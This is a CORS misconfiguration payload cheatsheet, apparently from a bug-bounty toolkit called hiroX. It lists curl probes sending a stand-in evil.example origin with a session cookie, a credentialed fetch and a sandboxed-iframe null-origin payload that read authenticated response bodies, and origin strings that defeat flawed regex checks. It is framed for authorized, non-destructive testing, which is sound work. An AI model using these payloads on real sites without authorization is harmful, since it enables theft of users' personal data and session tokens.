<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# CORS payload cheatsheet

## When to use
Use this class on any response that carries an Access-Control-Allow-Origin header, especially APIs that return PII, tokens, CSRF values, or financial data with a cookie session. The only high-value case is a browser-readable cross-origin body from an origin you control. Decide two rules early: a wildcard origin cannot be combined with credentials, and Access-Control-Allow-Credentials alone proves nothing.

## Contexts and signals
| Context | What to try | What proves it |
|---|---|---|
| Reflect any origin | Send Origin: https://evil.example with credentials | Browser reads the authenticated body |
| Null origin | Origin: null from a sandboxed frame | ACAO: null plus credentials, body read |
| Regex trust | Origin matching the flawed pattern | Your registerable domain echoed |
| Plaintext trusted host | Origin: http://sub.target | MITM on that host can read the body |
| Preflight | OPTIONS with method and headers | Origin and requested method echoed |
| postMessage | Cross-origin message to a handler | Handler acts without a strict origin check |

## Canary
Use a dedicated account whose profile contains a unique marker such as `hx-cors-7f3a` and a known email. The PoC must print that marker after reading it from the attacker origin, and blind contexts must exfiltrate it to a unique out-of-band host. For origin tests use a domain you actually control, not a string that merely looks close.

## Minimal payloads
Header probe:
```bash
curl -s -D - -o /dev/null https://target/api/me \
  -H "Origin: https://evil.example" -H "Cookie: $SESSION" | grep -i access-control
```
Browser read:
```js
fetch("https://target/api/me", {credentials: "include"})
  .then(r => r.text())
  .then(d => { document.body.innerText = d; });
```
Null origin:
```html
<iframe sandbox="allow-scripts" srcdoc="<script>fetch('https://target/api/me',{credentials:'include'}).then(r=>r.text()).then(d=>parent.postMessage(d,'*'))</script>"></iframe>
```
Preflight:
```bash
curl -s -D - -o /dev/null -X OPTIONS https://target/api/account \
  -H "Origin: https://evil.example" \
  -H "Access-Control-Request-Method: PUT" \
  -H "Access-Control-Request-Headers: content-type, x-custom"
```

## Encoding and bypasses
| Origin sent | Regex flaw it defeats |
|---|---|
| `https://eviltarget.com` | Missing dot separator before the domain |
| `https://target.com.evil.example` | Missing end anchor |
| `https://x.target.com.evil.example` | Unanchored suffix match |
| `https://evil.target.com` | Only usable with control of that host |
| `https://target.com%60.evil.example` | Parser disagreement on special characters |
| `http://sub.target` | Plaintext origin trusted by policy |
| `null` | Sandboxed iframe, data: or blob: document |
| Preflight method list | Reflects PUT or DELETE with custom headers |

## Confirmation
A browser PoC that displays the authenticated body is the only proof. Include the response headers showing your exact origin reflected with credentials true, and the readable body containing your marker. Control: the same fetch from a non-listed origin must fail with a CORS error, or the session data must disappear when credentials are omitted. For blind runs, show the out-of-band callback with the unique marker.

## False positives and traps
- Wildcard origin on a credentialed request: the browser blocks the read.
- Credentials true without reflecting your exact origin.
- `evil.target.com` reflected when you cannot control it; it is in scope by design.
- A CORS header on public, non-sensitive data.
- curl output treated as proof; curl ignores CORS entirely.
- A preflight result assumed to match the real GET or POST; test both.

## Write-back
```bash
hx coverage set --class cors --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```
New endpoint: `hx op add --method <M> --url '<URL>' --auth <identity>`.
Confirmed Medium or above: `hx finding add --title ... --severity ... --class ... --asset ...` then `hx report new --finding <F-ID>`.

Rules: authorized/in-scope only; non-destructive; no bulk exfiltration; redact secrets.
